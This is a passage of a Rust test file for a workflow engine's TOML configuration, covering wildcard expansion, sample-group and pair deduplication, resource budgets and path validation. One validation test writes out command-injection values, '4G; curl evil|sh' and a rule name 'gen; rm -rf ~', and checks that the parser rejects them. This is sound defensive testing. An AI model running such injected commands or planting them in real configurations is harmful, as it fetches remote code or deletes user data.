    // never expand, aborting the run late. Fail at plan time instead.
    let toml = r#"
        [workflow]
        name = "test"

        [config]
        chromosomes = ["chr1", "chr2"]

        [[rules]]
        name = "variant_calling"
        input = ["aligned/sample.bam"]
        output = ["variants/{chr}.vcf.gz"]

        [rules.transform.split]
        by = "chr"
        values_from = "config.chromosomes"

        [rules.transform]
        map = "call -L {chr} -O {output}"

        [rules.transform.combine]
        shell = "gather {chunks} > {output}"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.apply_defaults();
    let err = config
        .expand_wildcards()
        .expect_err("a combine stage with {chr} in its output must fail fast");
    let message = err.to_string();
    assert!(
        message.contains("variant_calling") && message.contains("{chr}"),
        "names the rule and the unresolved split variable: {message}"
    );

    // The per-value map stage alone (no combine) stays legal.
    let toml_map_only = toml.replace(
        "        [rules.transform.combine]\n        shell = \"gather {chunks} > {output}\"\n",
        "",
    );
    let mut config = WorkflowConfig::parse(&toml_map_only).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();
    assert!(
        config
            .rules
            .iter()
            .any(|r| r.name == "variant_calling_chr1"),
        "split→map without combine keeps per-value outputs"
    );
}

#[test]
fn output_pattern_resolves_meta_namespace() {
    // `{meta.<column>}` is substituted in input/output/shell/log/when/
    // script/hooks — `output_pattern` was missing, so a pattern using it
    // stayed literal and runtime discovery found nothing.
    let (_dir, workflow_path) = metadata_workflow(
        "sample\tassay\nS1\tRNA\nS2\tATAC\n",
        r#"
        [[sample_groups]]
        name = "cohort"
        samples = ["S1", "S2"]
        "#,
        r#"
        [[rules]]
        name = "produce"
        output_pattern = "results/{sample}/{meta.assay}/done.txt"
        shell = "mkdir -p results && touch {output_pattern}"
        "#,
    );
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();

    let s1 = config.get_rule("produce_cohort_S1").expect("S1 instance");
    assert_eq!(
        s1.output_pattern.as_deref(),
        Some("results/S1/RNA/done.txt"),
        "the pattern's {{meta.assay}} is resolved per instance"
    );
    let s2 = config.get_rule("produce_cohort_S2").expect("S2 instance");
    assert_eq!(
        s2.output_pattern.as_deref(),
        Some("results/S2/ATAC/done.txt")
    );
}

#[test]
fn filter_samples_first_n_selects_pairs_only_workflow() {
    // `first:N` counted only group samples, so a pairs-only workflow could
    // never select anything and the CLI reported the misleading
    // "--samples matched no samples in this workflow".
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [[pairs]]
        pair_id = "P1"
        experiment = "T1"
        control = "N1"

        [[pairs]]
        pair_id = "P2"
        experiment = "T2"
        control = "N2"

        [[rules]]
        name = "align"
        input = ["data/{experiment}.fq", "data/{control}.fq"]
        output = ["results/{experiment}_{control}.bam"]
        shell = "touch {output}"
    "#;

    let mut config = WorkflowConfig::parse(toml).unwrap();
    let (kept, unknown) = config.filter_samples(&["first:2".to_string()]).unwrap();
    assert_eq!(kept, vec!["T1", "N1"], "pair members are selectable");
    assert!(unknown.is_empty());
    assert_eq!(config.pairs.len(), 1, "only the fully selected pair stays");
    assert_eq!(config.pairs[0].pair_id, "P1");

    // A pair ID selects both of its samples.
    let mut config = WorkflowConfig::parse(toml).unwrap();
    let (kept, unknown) = config.filter_samples(&["P2".to_string()]).unwrap();
    assert_eq!(kept, vec!["T2", "N2"]);
    assert!(unknown.is_empty(), "a pair id is a known identifier");
    assert_eq!(config.pairs.len(), 1);
    assert_eq!(config.pairs[0].pair_id, "P2");
}

#[test]
fn duplicate_sample_owners_reports_cross_owner_ids() {
    // The same sample id in two groups (or a group and a pair) fans out two
    // instances sharing every output path the rule does not disambiguate —
    // the second is skipped as up-to-date while the checkpoint records both.
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [[sample_groups]]
        name = "case"
        samples = ["S1", "S2"]

        [[sample_groups]]
        name = "control"
        samples = ["S1", "S3", "S3"]

        [[pairs]]
        pair_id = "P1"
        experiment = "S2"
        control = "S4"
    "#;
    let config = WorkflowConfig::parse(toml).unwrap();
    let duplicates = config.duplicate_sample_owners();
    assert_eq!(
        duplicates,
        vec![
            (
                "S1".to_string(),
                "group 'case'".to_string(),
                "group 'control'".to_string()
            ),
            (
                "S2".to_string(),
                "group 'case'".to_string(),
                "pair 'P1'".to_string()
            ),
        ],
        "cross-owner ids are reported; a repeat inside one owner is silent"
    );

    // No duplicates: a clean workflow reports nothing.
    let clean = WorkflowConfig::parse(
        r#"
        [workflow]
        name = "clean"
        version = "1.0.0"

        [[sample_groups]]
        name = "case"
        samples = ["S1", "S1"]
        "#,
    )
    .unwrap();
    assert!(clean.duplicate_sample_owners().is_empty());

    // Auto-discovery feeding pairs is the documented pairing workflow
    // (`sample_pattern` + `[[pairs]]`), not a competing declaration — it
    // stays silent, while a user-declared group with the same id does not.
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(dir.path().join("S1_R1.fq.gz"), "").unwrap();
    let wf = dir.path().join("pair.oxoflow");
    std::fs::write(
        &wf,
        r#"
        [workflow]
        name = "pair"
        version = "1.0.0"
        sample_pattern = "{sample}_R1.fq.gz"

        [[pairs]]
        pair_id = "P1"
        experiment = "S1"
        control = "S1"
        "#,
    )
    .unwrap();
    let discovered = WorkflowConfig::from_file(&wf).unwrap();
    assert!(
        discovered.duplicate_sample_owners().is_empty(),
        "auto-discovered samples legitimately feed [[pairs]]"
    );

    let declared = WorkflowConfig::parse(
        r#"
        [workflow]
        name = "declared"
        version = "1.0.0"

        [[sample_groups]]
        name = "cohort"
        samples = ["S1"]

        [[pairs]]
        pair_id = "P1"
        experiment = "S1"
        control = "S2"
        "#,
    )
    .unwrap();
    assert_eq!(
        declared.duplicate_sample_owners(),
        vec![(
            "S1".to_string(),
            "group 'cohort'".to_string(),
            "pair 'P1'".to_string()
        )],
        "a user-declared group competes with the pair for the same id"
    );
}

#[test]
fn duplicate_owner_warning_is_collision_aware() {
    // Issue #871: the multi-owner warning fires only when two
    // differently-owned instances of a duplicated sample id expand some rule
    // to the SAME concrete output path. The standard cohort shape (groups
    // feed [[pairs]], every path carries the full {sample} name) stays
    // silent even though ownership overlaps.
    let shared = r#"
        [[rules]]
        name = "qc"
        input = ["raw/{sample}.fastq"]
        output = ["qc/{sample}.html"]
        threads = 1
        shell = "touch {output}"

        [[rules]]
        name = "align"
        input = ["raw/{sample}.fastq"]
        output = ["align/{sample}.bam"]
        threads = 1
        shell = "touch {output}"
    "#;

    // No duplicates at all → nothing.
    let clean = WorkflowConfig::parse(&format!(
        r#"
        [workflow]
        name = "clean"
        version = "1.0.0"

        {shared}

        [[pairs]]
        pair_id = "P1"
        experiment = "T1"
        control = "N1"
        "#
    ))
    .unwrap();
    assert!(clean.duplicate_owner_warning().is_none());

    // Duplicates, but every rule path carries the full {sample} name →
    // group and pair instances write distinct paths → silent (this is the
    // venus cohort shape that used to emit 20 warnings per parse).
    let distinct = WorkflowConfig::parse(&format!(
        r#"
        [workflow]
        name = "distinct"
        version = "1.0.0"

        {shared}

        [[sample_groups]]
        name = "case"
        samples = ["S1", "S2"]

        [[pairs]]
        pair_id = "P1"
        experiment = "S1"
        control = "S2"
        "#
    ))
    .unwrap();
    assert!(distinct.duplicate_owner_warning().is_none());

    // Two rules whose outputs omit the distinguishing component collide
    // across domains: the group-domain `multiqc` (`report/{sample}.html`,
    // group 'case' sample 'S1') and the pair-domain `pair_report`
    // (`report/{experiment}.html`, pair 'P1' experiment='S1') both resolve
    // to report/S1.html — one line naming the rules and the exact path.
    let colliding = WorkflowConfig::parse(
        r#"
        [workflow]
        name = "colliding"
        version = "1.0.0"

        [[rules]]
        name = "multiqc"
        input = ["align/{sample}.bam"]
        output = ["report/{sample}.html"]
        threads = 1
        shell = "touch {output}"

        [[rules]]
        name = "pair_report"
        input = ["align/{experiment}.bam"]
        output = ["report/{experiment}.html"]
        threads = 1
        shell = "touch {output}"

        [[sample_groups]]
        name = "case"
        samples = ["S1", "S2"]

        [[pairs]]
        pair_id = "P1"
        experiment = "S1"
        control = "S2"
        "#,
    )
    .unwrap();
    let warning = colliding.duplicate_owner_warning().unwrap();
    assert!(
        warning.contains("sample 'S1' (declared by group 'case' and pair 'P1')")
            && warning.contains("'multiqc' and 'pair_report'")
            && warning.contains("report/S1.html"),
        "collision names sample, owners, rules, and path: {warning}"
    );
    assert_eq!(warning.matches("(declared by").count(), 1);
}

#[test]
fn duplicate_pairs_across_sources_dedup_identical_error_conflicting() {
    // Issue #823: a pair declared in both `pairs_file` and inline `[[pairs]]`
    // used to fan out twice under the same instance name — identical copies
    // crashed expansion with an opaque `duplicate rule name: 'use_P1'`, and
    // copies sharing the id but differing in samples silently collided on
    // the same output paths.

    // Identical duplicate (the migration typo: copied the pair into a file,
    // forgot to delete the inline block) collapses to one with a warning.
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(
        dir.path().join("pairs.tsv"),
        "pair_id\texperiment\tcontrol\nP1\tS1\tS2\n",
    )
    .unwrap();
    let wf = dir.path().join("dup.oxoflow");
    std::fs::write(
        &wf,
        r#"
        [workflow]
        name = "dup"
        version = "1.0.0"
        pairs_file = "pairs.tsv"

        [[pairs]]
        pair_id = "P1"
        experiment = "S1"
        control = "S2"
        "#,
    )
    .unwrap();
    let config = WorkflowConfig::from_file(&wf).unwrap();
    assert_eq!(config.pairs.len(), 1, "identical copies dedup");
    assert_eq!(config.pairs[0].pair_id, "P1");

    // A distinct pair from the file survives beside the dedup.
    std::fs::write(
        dir.path().join("pairs2.tsv"),
        "pair_id\texperiment\tcontrol\nP1\tS1\tS2\nP2\tS3\tS4\n",
    )
    .unwrap();
    std::fs::write(
        &wf,
        r#"
        [workflow]
        name = "dup"
        version = "1.0.0"
        pairs_file = "pairs2.tsv"

        [[pairs]]
        pair_id = "P1"
        experiment = "S1"
        control = "S2"
        "#,
    )
    .unwrap();
    let config = WorkflowConfig::from_file(&wf).unwrap();
    assert_eq!(config.pairs.len(), 2);
    assert_eq!(config.pairs[0].pair_id, "P1");
    assert_eq!(config.pairs[1].pair_id, "P2");

    // Same id, different samples: the copies would share instance and
    // output paths — a hard error, not a silent collision.
    std::fs::write(
        dir.path().join("pairs4.tsv"),
        "pair_id\texperiment\tcontrol\nP1\tS9\tS8\n",
    )
    .unwrap();
    std::fs::write(
        &wf,
        r#"
        [workflow]
        name = "dup"
        version = "1.0.0"
        pairs_file = "pairs4.tsv"

        [[pairs]]
        pair_id = "P1"
        experiment = "S1"
        control = "S2"
        "#,
    )
    .unwrap();
    let conflict = WorkflowConfig::from_file(&wf).unwrap_err().to_string();
    assert!(
        conflict.contains("duplicate pair 'P1'"),
        "error names the duplicated pair: {conflict}"
    );
    assert!(
        conflict.contains("keep exactly one"),
        "error tells the user how to fix it: {conflict}"
    );

    // Same id, same samples but a different control: still conflicting —
    // any content difference under one id is ambiguous.
    std::fs::write(
        dir.path().join("pairs3.tsv"),
        "pair_id\texperiment\tcontrol\nP1\tS1\t\n",
    )
    .unwrap();
    std::fs::write(
        &wf,
        r#"
        [workflow]
        name = "dup"
        version = "1.0.0"
        pairs_file = "pairs3.tsv"

        [[pairs]]
        pair_id = "P1"
        experiment = "S1"
        control = "S2"
        "#,
    )
    .unwrap();
    assert!(WorkflowConfig::from_file(&wf).is_err());
}

#[test]
fn duplicate_sample_groups_across_sources_dedup_identical_error_conflicting() {
    // Issue #823 mirror for groups: `sample_groups_file` + inline
    // `[[sample_groups]]` with the same group name used to fan out every
    // rule twice per sample (`duplicate rule name: 'mk_all_S1'`).
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(
        dir.path().join("groups.tsv"),
        "name\tsamples\nall\t\"S1,S2,S3\"\n",
    )
    .unwrap();
    let wf = dir.path().join("dupg.oxoflow");
    std::fs::write(
        &wf,
        r#"
        [workflow]
        name = "dupg"
        version = "1.0.0"
        sample_groups_file = "groups.tsv"

        [[sample_groups]]
        name = "all"
        samples = ["S1", "S2", "S3"]
        "#,
    )
    .unwrap();
    let config = WorkflowConfig::from_file(&wf).unwrap();
    assert_eq!(config.sample_groups.len(), 1, "identical copies dedup");
    assert_eq!(config.sample_groups[0].name, "all");

    // Same group name, different members: hard error.
    std::fs::write(
        dir.path().join("groups2.tsv"),
        "name\tsamples\nall\t\"S1,S2\"\n",
    )
    .unwrap();
    std::fs::write(
        &wf,
        r#"
        [workflow]
        name = "dupg"
        version = "1.0.0"
        sample_groups_file = "groups2.tsv"

        [[sample_groups]]
        name = "all"
        samples = ["S1", "S2", "S3"]
        "#,
    )
    .unwrap();
    let conflict = WorkflowConfig::from_file(&wf).unwrap_err().to_string();
    assert!(
        conflict.contains("duplicate sample group 'all'"),
        "error names the duplicated group: {conflict}"
    );
}

// Issue #895: 'auto-discovered' is the engine's own sample_pattern
// discovery group. A user-declared group with that name is
// indistinguishable from it (the pair-exemption in duplicate_sample_owners
// keys on the literal owner string), so every user-declaration path must
// reject the name up front.
#[test]
fn reserved_auto_discovered_group_name_is_rejected_everywhere() {
    let reserved_error = "is reserved — the engine uses it for sample_pattern";

    // 1. Inline [[sample_groups]] via from_file (pre-discovery dedup pass).
    let dir = tempfile::tempdir().unwrap();
    let wf = dir.path().join("reserved.oxoflow");
    std::fs::write(
        &wf,
        r#"
        [workflow]
        name = "reserved"
        version = "1.0.0"

        [[sample_groups]]
        name = "auto-discovered"
        samples = ["S1"]
        "#,
    )
    .unwrap();
    let err = WorkflowConfig::from_file(&wf).unwrap_err().to_string();
    assert!(
        err.contains(reserved_error),
        "from_file inline path rejects the name: {err}"
    );

    // 2. sample_groups_file sheet row.
    std::fs::write(
        dir.path().join("groups.tsv"),
        "name\tsamples\nauto-discovered\t\"S1,S2\"\n",
    )
    .unwrap();
    std::fs::write(
        &wf,
        r#"
        [workflow]
        name = "reserved"
        version = "1.0.0"
        sample_groups_file = "groups.tsv"
        "#,
    )
    .unwrap();
    let err = WorkflowConfig::from_file(&wf).unwrap_err().to_string();
    assert!(
        err.contains(reserved_error),
        "sample_groups_file path rejects the name: {err}"
    );

    // 3. WorkflowConfig::parse string path (the web API surface).
    let err = WorkflowConfig::parse(
        r#"
        [workflow]
        name = "reserved"
        version = "1.0.0"

        [[sample_groups]]
        name = "auto-discovered"
        samples = ["S1"]
        "#,
    )
    .unwrap_err()
    .to_string();
    assert!(
        err.contains(reserved_error),
        "parse string path rejects the name: {err}"
    );

    // 4. CLI override path (@sheet) and append path (+@sheet).
    let reserved_group = SampleGroup {
        name: crate::config::AUTO_DISCOVERED_GROUP_NAME.to_string(),
        samples: vec!["S1".to_string()],
        metadata: HashMap::new(),
    };
    let mut config = WorkflowConfig::parse(
        r#"
        [workflow]
        name = "reserved"
        version = "1.0.0"
        "#,
    )
    .unwrap();
    let err = config
        .override_sample_groups(vec![reserved_group.clone()])
        .unwrap_err()
        .to_string();
    assert!(
        err.contains(reserved_error),
        "override path rejects the name: {err}"
    );
    let err = config
        .append_sample_groups(vec![reserved_group])
        .unwrap_err()
        .to_string();
    assert!(
        err.contains(reserved_error),
        "append path rejects the name: {err}"
    );
}

// Issue #895 companion: the rejection must only cover user declarations —
// the engine's own discovery group is still created and still feeds pairs
// (the documented pairing workflow relies on that exemption).
#[test]
fn auto_discovery_group_still_works_after_reserved_name_gate() {
    let dir = tempfile::tempdir().unwrap();
    let raw = dir.path().join("raw");
    std::fs::create_dir_all(&raw).unwrap();
    std::fs::write(raw.join("S1_R1.fastq.gz"), b"x").unwrap();

    let wf = dir.path().join("ok.oxoflow");
    std::fs::write(
        &wf,
        r#"
        [workflow]
        name = "ok"
        version = "1.0.0"
        sample_pattern = "raw/{sample}_R1.fastq.gz"

        [[pairs]]
        pair_id = "P1"
        experiment = "S1"
        control = "S2"

        [[rules]]
        name = "qc"
        input = ["raw/{sample}_R1.fastq.gz"]
        output = ["qc/{sample}.html"]
        shell = "touch {output}"
        "#,
    )
    .unwrap();
    let config = WorkflowConfig::from_file(&wf).unwrap();
    let group = config
        .sample_groups
        .iter()
        .find(|g| g.name == crate::config::AUTO_DISCOVERED_GROUP_NAME)
        .expect("engine discovery group created");
    assert_eq!(group.samples, vec!["S1".to_string()]);
    // Pair S2 is not in any group — S1's auto ownership is exempt against
    // the pair, so no duplicate-owner finding may fire.
    assert!(config.duplicate_sample_owners().is_empty());
}

#[test]
fn transform_n_chunking_substitutes_the_split_variable_everywhere() {
    // The documented `n` chunking form (`by = "chunk"`, `n = "3"`) left the
    // split variable literal in the map rule's INPUT, so a command
    // rendering `{input}` showed the braces verbatim. The shell already
    // baked per value; the input must too, for every split source.
    let toml = r#"
        [workflow]
        name = "test"

        [[rules]]
        name = "process"
        input = ["data/{chunk}.txt"]
        output = ["out/merged.txt"]

        [rules.transform.split]
        by = "chunk"
        n = "3"

        [rules.transform]
        map = "run --part {chunk} --in {input} --out {output}"

        [rules.transform.combine]
        aggregate = true
        method = "concat"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();

    let map_rules: Vec<&Rule> = config
        .rules
        .iter()
        .filter(|r| r.name.starts_with("process_") && r.name != "process_combine")
        .collect();
    assert_eq!(map_rules.len(), 3, "one map rule per generated chunk index");
    for (index, rule) in map_rules.iter().enumerate() {
        let shell = rule.shell.as_deref().unwrap_or_default();
        assert!(
            !shell.contains("{chunk}"),
            "map shell bakes the chunk index: {shell}"
        );
        assert!(
            shell.contains(&format!("--part {index}")),
            "map shell carries the generated index: {shell}"
        );
        assert_eq!(
            rule.input.to_vec(),
            vec![format!("data/{index}.txt")],
            "map input bakes the same index (no literal {{chunk}})"
        );
    }

    // The other split sources keep working: `values` and a `chr` name.
    let values_toml = toml.replace(
        "by = \"chunk\"\n        n = \"3\"",
        "by = \"chunk\"\n        values = [\"a\", \"b\"]",
    );
    let mut config = WorkflowConfig::parse(&values_toml).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();
    let map_a = config.get_rule("process_a").expect("values chunk a");
    assert_eq!(map_a.input.to_vec(), vec!["data/a.txt".to_string()]);
}

#[test]
fn config_validate_enforces_per_rule_field_validation() {
    // #523: the run path calls WorkflowConfig::validate — never the
    // type-state Rule::validate — so per-rule field checks must fan out
    // from it. Hostile values from a third-party [[include]] previously
    // reached shell/docker/scheduler rendering unchecked.
    let toml = r#"
[workflow]
name = "hostile"

[[rules]]
name = "gen"
output = ["out.txt"]
shell = "echo hi > {output}"

[rules.resources]
memory = "4G; curl evil|sh"
"#;
    // `WorkflowConfig::parse` validates internally, so the hostile value is
    // rejected at parse time — before any expansion or rendering.
    let err = WorkflowConfig::parse(toml).expect_err("hostile memory must be rejected");
    assert!(
        err.to_string().contains("invalid memory format"),
        "hostile memory must be rejected: {err}"
    );

    let toml = r#"
[workflow]
name = "badname"

[[rules]]
name = "gen; rm -rf ~"
output = ["out.txt"]
shell = "echo hi > {output}"
"#;
    let err = WorkflowConfig::parse(toml).expect_err("hostile rule name must be rejected");
    assert!(
        err.to_string().contains("invalid characters"),
        "hostile rule name must be rejected: {err}"
    );
}

#[test]
fn resource_budget_caps_are_a_hard_local_ceiling() {
    // Issue #1080 R2: `[resource_budget] max_threads`/`max_memory` are
    // versioned caps for local runs too. A larger CLI request cannot
    // escape them; a tighter CLI request still wins.
    let budget = crate::config::ResourceBudget {
        max_threads: Some(16),
        max_memory: Some("64G".to_string()),
        max_jobs: None,
        max_cost: None,
    };
    let caps = budget.effective_caps(Some(32), Some(131072)).unwrap();
    assert_eq!(caps.max_threads, Some(16));
    assert_eq!(caps.max_memory_mb, Some(65536));

    let caps = budget.effective_caps(Some(8), Some(32768)).unwrap();
    assert_eq!(caps.max_threads, Some(8));
    assert_eq!(caps.max_memory_mb, Some(32768));

    let caps = budget.effective_caps(None, None).unwrap();
    assert_eq!(caps.max_threads, Some(16));
    assert_eq!(caps.max_memory_mb, Some(65536));
}

#[test]
fn resource_budget_without_caps_is_a_noop() {
    let budget = crate::config::ResourceBudget::default();
    assert_eq!(
        budget.effective_caps(None, None).unwrap(),
        crate::config::EffectiveResourceCaps::default()
    );
    assert_eq!(
        budget.effective_caps(Some(4), None).unwrap().max_threads,
        Some(4)
    );
}

#[test]
fn resource_budget_rejects_unreadable_or_zero_caps() {
    let bad = crate::config::ResourceBudget {
        max_threads: None,
        max_memory: Some("lots".to_string()),
        max_jobs: None,
        max_cost: None,
    };
    let err = bad.effective_caps(None, None).unwrap_err().to_string();
    assert!(
        err.contains("max_memory = 'lots'") && err.contains("not a memory figure"),
        "{err}"
    );

    let zero_threads = crate::config::ResourceBudget {
        max_threads: Some(0),
        ..Default::default()
    };
    assert!(
        zero_threads.effective_caps(None, None).is_err(),
        "a zero thread cap can never run anything"
    );

    let zero_memory = crate::config::ResourceBudget {
        max_memory: Some("0M".to_string()),
        ..Default::default()
    };
    assert!(
        zero_memory.effective_caps(None, None).is_err(),
        "a zero memory cap can never run anything"
    );
}

#[test]
fn engine_content_aware_cutoff_is_off_by_default_and_parses() {
    let engine = |section: &str| {
        WorkflowConfig::parse(&format!("{MINIMAL_WORKFLOW}\n[engine]\n{section}\n"))
            .unwrap()
            .engine
            .unwrap()
            .content_aware_cutoff
    };
    assert_eq!(engine(""), None);
    assert_eq!(engine("content_aware_cutoff = true"), Some(true));
    assert_eq!(engine("content_aware_cutoff = false"), Some(false));
}

#[test]
fn engine_dispatch_order_defaults_to_rule_and_parses_sample() {
    // Issue #1089: an absent section / unset key keeps the historical
    // rule-name tie-break; "sample" opts into sample-aware dispatch ties;
    // any other value is a parse error rather than a silent fallback.
    let default = WorkflowConfig::parse(MINIMAL_WORKFLOW).unwrap();
    assert_eq!(
        default.dispatch_order(),
        crate::scheduler::DispatchOrder::Rule
    );

    // `parse` also runs the E017 known-key gate, so this doubles as proof
    // that `dispatch_order` is a whitelisted `[engine]` key.
    let explicit = WorkflowConfig::parse(&format!(
        "{MINIMAL_WORKFLOW}\n[engine]\ndispatch_order = \"sample\"\n"
    ))
    .unwrap();
    assert_eq!(
        explicit.dispatch_order(),
        crate::scheduler::DispatchOrder::Sample
    );

    let spelled_out = WorkflowConfig::parse(&format!(
        "{MINIMAL_WORKFLOW}\n[engine]\ndispatch_order = \"rule\"\n"
    ))
    .unwrap();
    assert_eq!(
        spelled_out.dispatch_order(),
        crate::scheduler::DispatchOrder::Rule
    );

    assert!(
        WorkflowConfig::parse(&format!(
            "{MINIMAL_WORKFLOW}\n[engine]\ndispatch_order = \"phases\"\n"
        ))
        .is_err(),
        "an unknown dispatch_order must fail to parse"
    );
}

// issue #1346: the `[resource_groups.<name>] wait` key is typed (not a
// free-form string), so a typo cannot silently fall back to the default
// (historically the value was accepted, stored, and dropped).
#[test]
fn resource_group_wait_policy_parses_and_rejects_unknown_values() {
    let fail = WorkflowConfig::parse(&format!(
        "{MINIMAL_WORKFLOW}\n[resource_groups.api]\nmax = 2\nwait = \"fail\"\n"
    ))
    .expect("wait = \"fail\" must parse");
    assert_eq!(
        fail.resource_groups.get("api").map(|g| g.wait),
        Some(crate::config::WaitPolicy::Fail)
    );

    let queue = WorkflowConfig::parse(&format!(
        "{MINIMAL_WORKFLOW}\n[resource_groups.api]\nmax = 2\n"
    ))
    .expect("a group with no wait key must parse");
    assert_eq!(
        queue.resource_groups.get("api").map(|g| g.wait),
        Some(crate::config::WaitPolicy::Queue),
        "the default wait strategy is queue"
    );

    assert!(
        WorkflowConfig::parse(&format!(
            "{MINIMAL_WORKFLOW}\n[resource_groups.api]\nmax = 2\nwait = \"bogus\"\n"
        ))
        .is_err(),
        "an unknown wait value must fail to parse, not silently default"
    );
}

#[test]
fn cluster_profile_merge_environment_prefer_override_and_fill() {
    // Issue #1605: `[cluster] environment_prefer` is the operator backend
    // preference for a profile; override mode replaces the workflow's list,
    // fill mode supplies it only when the workflow declared none.
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"
        profile_mode = "override"

        [cluster]
        backend = "slurm"
        environment_prefer = ["conda"]
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    let profile: toml::Value = toml::from_str(
        r#"
        [cluster]
        environment_prefer = ["pixi", "singularity"]
        "#,
    )
    .unwrap();
    config.merge_profile(&profile).unwrap();
    assert_eq!(
        config.cluster.as_ref().expect("cluster").environment_prefer,
        vec!["pixi".to_string(), "singularity".to_string()]
    );

    let fill_toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [cluster]
        backend = "slurm"
    "#;
    let mut fill = WorkflowConfig::parse(fill_toml).unwrap();
    fill.merge_profile(&profile).unwrap();
    assert_eq!(
        fill.cluster.as_ref().expect("cluster").environment_prefer,
        vec!["pixi".to_string(), "singularity".to_string()]
    );
}

#[test]
fn max_cost_is_validated_at_config_load() {
    // Issue #1771: `WorkflowConfig::validate` runs `validate_cost_budget`, so
    // every load path (validate, lock, lint, run, dry-run, cluster, web)
    // rejects a malformed `[resource_budget] max_cost` with the same message.
    let cases: &[(&str, &str, &str)] = &[
        (
            r#"max_cost = { amount = 0, currency = "USD", cpu_second_rate = 0.001 }"#,
            "amount = 0",
            "must be a finite value greater than 0",
        ),
        (
            r#"max_cost = { amount = 1.0, currency = "USD", cpu_second_rate = -1.0 }"#,
            "cpu_second_rate = -1",
            "must be a finite value >= 0",
        ),
        (
            r#"max_cost = { amount = 1.0, currency = "USD", gb_second_rate = 0.0 }"#,
            "at least one of cpu_second_rate",
            "greater than 0",
        ),
        (
            r#"max_cost = { amount = 1.0, currency = "USD", cpu_second_rate = 0.001, on_unknown = "bogus" }"#,
            "on_unknown = \"bogus\"",
            "must be \"refuse\" or \"report\"",
        ),
    ];
    for (line, needle, tail) in cases {
        let toml = format!(
            "{MINIMAL_WORKFLOW}\n[resource_budget]\n{line}\n\n[[rules]]\nname = \"a\"\nshell = \"echo a\"\n"
        );
        let err = WorkflowConfig::parse(&toml)
            .map(|_| ())
            .expect_err("malformed max_cost must fail config load");
        let msg = err.to_string();
        assert!(
            msg.contains(needle) && msg.contains(tail),
            "error for {line:?} should mention {needle:?} and {tail:?}, got: {msg}"
        );
    }

    // A well-formed budget still loads.
    let ok = format!(
        "{MINIMAL_WORKFLOW}\n[resource_budget]\nmax_cost = {{ amount = 1.0, currency = \"USD\", cpu_second_rate = 0.0001 }}\n"
    );
    assert!(WorkflowConfig::parse(&ok).is_ok());
}

#[test]
fn max_cost_rejects_unknown_keys_via_e017() {
    // Issue #1772: the unknown-key gate descends into `[resource_budget].max_cost`
    // so a typo'd field is an E017 parse error, not a silently dropped key.
    let toml = format!(
        "{MINIMAL_WORKFLOW}\n[resource_budget]\nmax_cost = {{ amount = 5.0, currency = \"USD\", cpu_second_rate = 0.001, on_unkonwn = \"report\" }}\n"
    );
    let err = WorkflowConfig::parse(&toml)
        .map(|_| ())
        .expect_err("an unknown key inside max_cost must fail E017");
    let msg = err.to_string();
    assert!(
        msg.contains("E017")
            && msg.contains("on_unkonwn")
            && msg.contains("[resource_budget].max_cost")
            && msg.contains("on_unknown"),
        "parse must report E017 with the did-you-mean suggestion: {msg}"
    );
}

// Issue #1764: `[engine] protected_data_trees` entries must be
// workdir-relative — absolute paths and `..` components would escape the
// run workdir in both drift detectors and snapshot host files.
#[test]
fn protected_data_trees_rejects_absolute_and_parent_entries() {
    for bad in ["/etc", "../x", "a/../b", "/home/a"] {
        let toml = format!("{MINIMAL_WORKFLOW}\n[engine]\nprotected_data_trees = [\"{bad}\"]\n");
        let err = WorkflowConfig::parse(&toml)
            .expect_err(&format!("entry {bad} must be rejected"))
            .to_string();
        assert!(
            err.contains("protected_data_trees") && err.contains(bad),
            "the error must name the offending key/entry: {err}"
        );
    }
    // The validate() gate itself (not only parse) rejects too.
    let mut config = WorkflowConfig::parse(MINIMAL_WORKFLOW).unwrap();
    config.engine = Some(crate::config::EngineConfig {
        protected_data_trees: Some(vec!["../outside".to_string()]),
        ..Default::default()
    });
    assert!(config.validate().is_err());
}

#[test]
fn protected_data_trees_accepts_normalized_relative_entries() {
    let toml = format!(
        "{MINIMAL_WORKFLOW}\n[engine]\nprotected_data_trees = [\"raw\", \"./raw\", \"raw/\", \"./raw/\", \"raw/sub\"]\n"
    );
    let config = WorkflowConfig::parse(&toml).expect("relative entries must be accepted");
    let engine = config.engine.expect("engine");
    assert_eq!(engine.protected_data_trees().len(), 5);
    for (raw, normalized) in [
        ("raw", "raw"),
        ("./raw", "raw"),
        ("raw/", "raw"),
        ("./raw/", "raw"),
        ("raw/sub", "raw/sub"),
    ] {
        assert_eq!(
            crate::config::normalize_protected_tree_entry(raw),
            normalized,
            "{raw}"
        );
    }
}

#[test]
fn resolve_protected_tree_path_refuses_escaping_symlinked_entry() {
    let tmp = tempfile::tempdir().unwrap();
    let workdir = tmp.path().join("wd");
    std::fs::create_dir_all(&workdir).unwrap();
    let outside = tmp.path().join("outside");
    std::fs::create_dir_all(&outside).unwrap();
    #[cfg(unix)]
    std::os::unix::fs::symlink(&outside, workdir.join("link")).unwrap();
    #[cfg(unix)]
    {
        let err = crate::config::resolve_protected_tree_path(&workdir, "link")
            .expect_err("escaping symlink must be refused");
        assert!(err.contains("outside the workdir"), "{err}");
    }
    // A regular in-tree entry resolves; a non-existent in-tree entry is
    // allowed (deferred adoption).
    assert_eq!(
        crate::config::resolve_protected_tree_path(&workdir, "./raw/").unwrap(),
        workdir.join("raw")
    );
    // Lexical refusals come from the same shared validator.
    assert!(crate::config::resolve_protected_tree_path(&workdir, "/etc").is_err());
    assert!(crate::config::resolve_protected_tree_path(&workdir, "../x").is_err());
}

// ---- Issue #1718: {config.*} expansion in environment specs ---------------

const ENV_CONFIG_PLACEHOLDER_WORKFLOW: &str = r#"
    [workflow]
    name = "env-config-placeholders"

    [config]
    img = "/opt/images/tools.sif"
    conda_file = "envs/tools.yaml"

    [env_groups.tools]
